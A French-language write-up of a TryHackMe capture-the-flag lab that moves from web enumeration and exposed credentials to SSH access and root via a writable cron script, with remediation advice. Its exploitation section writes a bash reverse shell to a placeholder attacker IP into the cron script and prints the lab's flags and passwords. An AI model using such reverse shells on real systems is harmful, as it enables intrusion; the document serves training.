# TryHackMe - Linux Privilege Escalation Room

![Platform](https://img.shields.io/badge/Platform-TryHackMe-red)
![OS](https://img.shields.io/badge/OS-Ubuntu-orange)
![Difficulty](https://img.shields.io/badge/Focus-Privilege%20Escalation-blue)

---

# Informations générales

| Élément            | Valeur                                            |
| ------------------ | ------------------------------------------------- |
| Plateforme         | TryHackMe                                         |
| Adresse IP cible   | 10.113.146.202                                    |
| Système            | Linux Ubuntu                                      |
| Objectif           | Obtenir un accès root                             |
| Méthode principale | Web Enumeration + SSH + Cron Privilege Escalation |

---

# 1. Reconnaissance

## Scan Nmap

Commande utilisée :

```bash
nmap -sV -sC 10.113.146.202
```

Résultat :

```
80/tcp      open  http     nginx 1.16.1
6498/tcp    open  ssh      OpenSSH 7.6p1 Ubuntu
65524/tcp   open  http     Apache 2.4.43
```

Services identifiés :

| Port  | Service     | Information        |
| ----- | ----------- | ------------------ |
| 80    | HTTP nginx  | Site web principal |
| 6498  | SSH         | Accès distant      |
| 65524 | HTTP Apache | Second serveur web |

---

# 2. Énumération Web

## Port 80

Recherche de répertoires :

```bash
gobuster dir \
-u http://10.113.146.202 \
-w /usr/share/wordlists/dirb/common.txt
```

Résultat :

```
/hidden
/index.html
/robots.txt
```

---

## Répertoire caché

Commande :

```bash
gobuster dir \
-u http://10.113.146.202/hidden/ \
-w /usr/share/wordlists/dirb/common.txt \
-x php,txt,html
```

Résultat :

```
/whatever
/index.html
```

---

# 3. Découverte des flags Web

## Flag 1

Chemin :

```
/hidden/
```

Résultat :

```
flag{f1rs7_fl4g}
```

---

## Flag 2

Analyse du code source HTML.

Information trouvée :

```
ObsJmP173N2X6dOrAgEAL0Vu
```

Cette valeur correspondait au chemin :

```
/n0th1ng3ls3m4tt3r
```

Accès :

```
http://10.113.146.202:65524/n0th1ng3ls3m4tt3r/
```

Contenu découvert :

```
940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81
```

Information associée :

```
mypasswordforthatjob
```

---

# 4. Analyse robots.txt

URL :

```
http://10.113.146.202:65524/robots.txt
```

Contenu :

```
User-Agent:*
Disallow:/

User-Agent:a18672860d0510e5ab6699730763b250
Allow:/
```

Le serveur autorise uniquement un User-Agent spécifique.

Cette information permet d'accéder à une ressource cachée.

---

# 5. Obtention des identifiants SSH

Une chaîne binaire a été découverte :

```
01101001 01100011 01101111 ...
```

Décodage :

```
iconvertedmypasswordtobinary
```

Identifiants :

```
Username:
boring

Password:
iconvertedmypasswordtobinary
```

Connexion :

```bash
ssh boring@10.113.146.202 -p 6498
```

Accès obtenu :

```
boring@kral4-PC
```

---

# 6. Énumération locale

Utilisation de LinPEAS.

Fichier intéressant détecté :

```
/var/www/.mysecretcronjob.sh
```

Contenu :

```bash
#!/bin/bash
# i will run as root
```

Permissions :

```bash
ls -l /var/www/.mysecretcronjob.sh
```

Résultat :

```
-rwxr-xr-x 1 boring boring
```

Analyse :

Le fichier appartient à l'utilisateur `boring` mais est exécuté automatiquement par `root`.

---

# 7. Privilege Escalation

Analyse du cron :

```bash
cat /etc/crontab
```

Entrée vulnérable :

```cron
* * * * * root cd /var/www/ && sudo bash .mysecretcronjob.sh
```

Problème :

```
Utilisateur boring
        |
        |
Modification du script
        |
        |
Cron exécuté par root
        |
        |
Privilèges root
```

---

# 8. Exploitation

Modification du script :

```bash
nano /var/www/.mysecretcronjob.sh
```

Ajout :

```bash
bash -i >& /dev/tcp/KALI_IP/8081 0>&1
```

Listener :

```bash
nc -lvnp 8081
```

Après exécution du cron :

Shell obtenu :

```
root@kral4-PC:/var/www#
```

Vérification :

```bash
whoami
```

Résultat :

```
root
```

---

# 9. Root Flag

Recherche :

```bash
ls -la /root
```

Découverte :

```
.root.txt
```

Lecture :

```bash
cat /root/.root.txt
```

---

# Vulnérabilités identifiées

| Vulnérabilité                         | Gravité  |
| ------------------------------------- | -------- |
| Informations sensibles exposées       | Moyen    |
| Credentials exposés                   | Élevé    |
| Cron job exécuté avec privilèges root | Critique |

---

# Recommandations

## Web

* Ne pas exposer d'informations sensibles.
* Ne pas considérer robots.txt comme une protection.
* Protéger les fichiers internes.

## Authentification

* Utiliser des clés SSH.
* Éviter les mots de passe faibles ou exposés.

## Cron

* Les scripts exécutés par root doivent appartenir à root.
* Supprimer les permissions d'écriture aux utilisateurs standards.

Exemple :

```bash
chown root:root script.sh
chmod 700 script.sh
```

---

# Conclusion

Cette machine a été compromise grâce à une mauvaise configuration de permissions sur un script Cron.

La chaîne complète :

```
Web Enumeration
        ↓
Information Disclosure
        ↓
SSH Access
        ↓
Cron Misconfiguration
        ↓
Root Shell
```

Résultat final :

✅ Accès utilisateur obtenu
✅ Élévation de privilèges réussie
✅ Accès root obtenu
